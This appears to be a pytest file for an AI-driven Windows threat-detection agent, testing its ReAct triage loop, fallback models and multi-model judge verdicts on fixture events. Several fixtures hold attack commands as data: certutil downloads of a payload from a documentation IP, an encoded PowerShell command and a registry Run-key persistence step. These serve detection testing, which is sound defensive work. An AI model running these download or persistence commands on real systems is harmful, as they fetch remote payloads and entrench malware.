from datetime import datetime, timezone

from globalban.agent.runtime import AgentRuntime
from globalban.models.events import WindowsEvent


def test_runtime_plans_without_executing_by_default():
    event = WindowsEvent(
        timestamp=datetime.now(timezone.utc),
        event_id=4688,
        provider="fixture",
        fields={"TargetUserName": "alice", "NewProcessName": "powershell.exe"},
    )

    run = AgentRuntime().run((event,), risk_score=90)

    assert run.plan.tools
    assert run.results == ()


def test_runtime_keeps_unwired_tools_explicitly_failed():
    event = WindowsEvent(
        timestamp=datetime.now(timezone.utc),
        event_id=1102,
        provider="fixture",
        fields={"TargetUserName": "alice"},
    )

    run = AgentRuntime().run((event,), risk_score=90, execute=True)

    assert run.results
    assert all(not result.ok for result in run.results)
    assert {result.error for result in run.results} <= {
        "tool handler is not wired",
        "explicit approval is required",
    }


def test_runtime_executes_iterative_react_loop_with_model_chosen_tools():
    event = WindowsEvent(
        timestamp=datetime.now(timezone.utc),
        event_id=4688,
        provider="Microsoft-Windows-Security-Auditing",
        host="DESKTOP-3K305I1",
        fields={
            "SubjectUserName": "user_vanphong",
            "ProcessId": "4412",
            "ParentProcessId": "1100",
            "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -EncodedCommand SQBFAFgA",
        },
    )

    # Simulate a local Qwen/Llama model choosing tools step by step in ReAct format
    scripted_llm_replies = iter(
        [
            '{"thought": "First inspect the process creation tree.", "action": "process_monitor", "action_input": {"host": "DESKTOP-3K305I1"}}',
            '{"thought": "Now collect related security events.", "action": "security_event_collector", "action_input": {"event_ids": [4688, 4104]}}',
            '{"thought": "Look up threat intelligence for the encoded PowerShell command.", "action": "threat_intelligence_lookup", "action_input": {"indicator": "T1059.001"}}',
            '{"thought": "All evidence gathered.", "action": "FINAL_ANSWER", "action_input": {}, "final_answer": "Confirmed T1059.001 malicious PowerShell execution."}',
        ]
    )

    run = AgentRuntime().run_react_loop(
        "Investigate suspicious PowerShell execution on DESKTOP-3K305I1",
        events=(event,),
        llm_step_fn=lambda _msgs: next(scripted_llm_replies),
        max_steps=5,
        risk_score=85,
    )

    assert len(run.react_steps) == 3
    assert [s.action for s in run.react_steps] == [
        "process_monitor",
        "security_event_collector",
        "threat_intelligence_lookup",
    ]
    assert run.plan.tools == (
        "process_monitor",
        "security_event_collector",
        "threat_intelligence_lookup",
    )
    assert all(r.ok for r in run.results)
    assert "Confirmed T1059.001" in run.final_answer


def test_all_four_react_as_detector_capabilities():
    from globalban.baseline.entity_profiler import EntityProfiler

    profiler = EntityProfiler()
    # Train office user (only uses word/chrome 08:00-17:00) and dev user (uses powershell/tasklist 09:00-19:00)
    profiler.fit_event(
        {
            "timestamp": "2026-11-01T09:00:00Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "event_id": 4688,
            "fields": {"SubjectUserName": "user_vanphong", "NewProcessName": "C:\\App\\WINWORD.EXE"},
        }
    )
    profiler.fit_event(
        {
            "timestamp": "2026-11-01T10:00:00Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_dev",
            "event_id": 4688,
            "fields": {
                "SubjectUserName": "user_dev",
                "NewProcessName": "C:\\Windows\\System32\\powershell.exe",
                "CommandLine": "powershell.exe Get-Process",
            },
        }
    )

    # 1. ReAct Mode #1: Grey-Zone Triage (certutil in working hours starts at score 45 -> promoted to >=85 ALERT)
    grey_events = [
        {
            "timestamp": "2026-11-11T15:30:00Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "event_id": 4688,
            "fields": {
                "SubjectUserName": "user_vanphong",
                "NewProcessName": "C:\\Windows\\System32\\certutil.exe",
                "CommandLine": "certutil.exe -urlcache -split -f http://198.51.100.7/update.cab C:\\Users\\Public\\update.cab",
            },
        }
    ]
    run_grey = AgentRuntime().run_react_loop(
        "Grey-zone triage on certutil execution",
        events=grey_events,
        entity_profiler=profiler,
        risk_score=45,
    )
    assert run_grey.detection_verdict is not None
    assert run_grey.detection_verdict.verdict_type == "GREY_ZONE_PROMOTED"
    assert run_grey.detection_verdict.is_anomaly is True
    assert run_grey.detection_verdict.final_score >= 85
    assert "grey_zone_triage_promotion" in run_grey.detection_verdict.active_react_patterns

    # 2. ReAct Mode #2: Cross-Channel Event Correlation (linking 4624 remote IP and 4104 via LogonId 0x1a4f2c)
    cross_events = [
        {
            "timestamp": "2026-11-10T21:00:00Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "event_id": 4624,
            "fields": {"TargetUserName": "user_vanphong", "TargetLogonId": "0x1a4f2c", "IpAddress": "198.51.100.45"},
        },
        {
            "timestamp": "2026-11-10T21:00:05Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "event_id": 4104,
            "fields": {
                "SubjectUserName": "user_vanphong",
                "SubjectLogonId": "0x1a4f2c",
                "ScriptBlockText": "powershell.exe -EncodedCommand SQBFAFgA",
            },
        },
    ]
    run_cross = AgentRuntime().run_react_loop(
        "Cross-channel correlation by LogonId",
        events=cross_events,
        entity_profiler=profiler,
        risk_score=70,
    )
    assert run_cross.detection_verdict is not None
    assert "cross_channel_correlation" in run_cross.detection_verdict.active_react_patterns
    assert "198.51.100.45" in run_cross.detection_verdict.correlated_source_ips

    # 3. ReAct Mode #3: Multi-Stage Kill-Chain Hunting (Discovery -> Sysmon Event 13 Registry Run Persistence)
    killchain_events = [
        {
            "timestamp": "2026-11-11T01:40:00Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "event_id": 4688,
            "fields": {
                "SubjectUserName": "user_vanphong",
                "NewProcessName": "C:\\Windows\\System32\\reg.exe",
                "CommandLine": "reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Sync",
            },
        },
        {
            "timestamp": "2026-11-11T01:40:02Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_vanphong",
            "event_id": 13,
            "fields": {
                "SubjectUserName": "user_vanphong",
                "TargetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Sync",
            },
        },
    ]
    run_kc = AgentRuntime().run_react_loop(
        "Multi-stage kill-chain hunting",
        events=killchain_events,
        entity_profiler=profiler,
        risk_score=50,
    )
    assert run_kc.detection_verdict is not None
    assert run_kc.detection_verdict.verdict_type == "KILL_CHAIN_DETECTED"
    assert "multi_stage_kill_chain" in run_kc.detection_verdict.active_react_patterns
    assert "persistence" in run_kc.detection_verdict.kill_chain_stages

    # 4. ReAct Mode #4: Sigma vs. UEBA Arbitration (Suppressing Low Sigma FP on Dev, Promoting Critical Sigma 1102)
    dev_fp_events = [
        {
            "timestamp": "2026-11-10T10:15:00Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_dev",
            "event_id": 4688,
            "fields": {
                "SubjectUserName": "user_dev",
                "NewProcessName": "C:\\Windows\\System32\\powershell.exe",
                "CommandLine": "powershell.exe Get-Process",
            },
        }
    ]
    run_fp = AgentRuntime().run_react_loop(
        "Arbitrate Sigma low alert on developer routine",
        events=dev_fp_events,
        entity_profiler=profiler,
        risk_score=20,
    )
    assert run_fp.detection_verdict is not None
    assert run_fp.detection_verdict.verdict_type == "FALSE_POSITIVE_SUPPRESSED"
    assert run_fp.detection_verdict.is_anomaly is False
    assert "sigma_vs_ueba_arbitration_suppress_fp" in run_fp.detection_verdict.active_react_patterns

    crit_sigma_events = [
        {
            "timestamp": "2026-11-11T10:30:00Z",
            "host": "DESKTOP-3K305I1",
            "username": "user_dev",
            "event_id": 1102,
            "fields": {"SubjectUserName": "user_dev"},
        }
    ]
    run_crit = AgentRuntime().run_react_loop(
        "Arbitrate single Event 1102 in working hours",
        events=crit_sigma_events,
        entity_profiler=profiler,
        risk_score=25,
    )
    assert run_crit.detection_verdict is not None
    assert run_crit.detection_verdict.verdict_type == "SIGMA_CRITICAL_CONFIRMED"
    assert run_crit.detection_verdict.is_anomaly is True
    assert run_crit.detection_verdict.final_score >= 90
    assert "multi_model_consensus_judge" in run_crit.detection_verdict.active_react_patterns
    assert len(run_crit.detection_verdict.consensus_votes) >= 2
    assert run_crit.detection_verdict.consensus_agreement == 1.0


def test_react_auto_fallback_chain_and_multi_model_consensus_judge():
    event = WindowsEvent(
        timestamp=datetime.now(timezone.utc),
        event_id=4688,
        provider="Microsoft-Windows-Security-Auditing",
        host="DESKTOP-3K305I1",
        fields={
            "SubjectUserName": "user_vanphong",
            "NewProcessName": "C:\\Windows\\System32\\certutil.exe",
            "CommandLine": "certutil.exe -urlcache -split -f http://198.51.100.7/payload.exe",
        },
    )

    # Primary LLM fails (e.g. model not pulled or malformed output), secondary fallback model succeeds
    def _failing_primary_llm(_msgs):
        raise RuntimeError("Primary model connection timeout")

    fallback_replies = iter(
        [
            '{"thought": "Fallback model inspecting process tree.", "action": "process_monitor", "action_input": {"host": "DESKTOP-3K305I1"}}',
            '{"thought": "Fallback model concluding.", "action": "FINAL_ANSWER", "action_input": {}, "final_answer": "Fallback model confirmed LOLBin execution."}',
        ]
    )

    # Multi-model consensus judge votes using the 3 installed local models (qwen2.5:7b-instruct + deepseek-r1:7b + qwen2.5-coder:3b-instruct)
    judge_vote_callbacks = {
        "qwen2.5:7b-instruct": lambda _ev: '{"score": 88, "is_anomaly": true, "rationale": "Primary judge detects certutil LOLBin"}',
        "deepseek-r1:7b": lambda _ev: '<think>Analyzing grey-zone certutil execution in office hours...</think>{"score": 90, "is_anomaly": true, "rationale": "DeepSeek-R1 deep reasoning judge confirms anomalous LOLBin download"}',
        "qwen2.5-coder:3b-instruct": lambda _ev: '{"score": 89, "is_anomaly": true, "rationale": "Coder judge flags -urlcache -split download command"}',
    }

    run = AgentRuntime().run_react_loop(
        "Investigate grey-zone certutil execution with multi-model consensus and fallback",
        events=(event,),
        llm_step_fn=_failing_primary_llm,
        fallback_llm_step_fns=[("deepseek-r1:7b", lambda _m: next(fallback_replies))],
        judge_models=("qwen2.5:7b-instruct", "deepseek-r1:7b", "qwen2.5-coder:3b-instruct"),
        judge_vote_fns=judge_vote_callbacks,
        max_steps=4,
        risk_score=45,
    )

    assert run.detection_verdict is not None
    assert run.detection_verdict.fallback_used is True
    assert run.detection_verdict.is_anomaly is True
    assert run.detection_verdict.final_score >= 85
    assert run.detection_verdict.judge_models == (
        "qwen2.5:7b-instruct",
        "deepseek-r1:7b",
        "qwen2.5-coder:3b-instruct",
    )
    assert len(run.detection_verdict.consensus_votes) == 3
    assert run.detection_verdict.consensus_agreement == 1.0


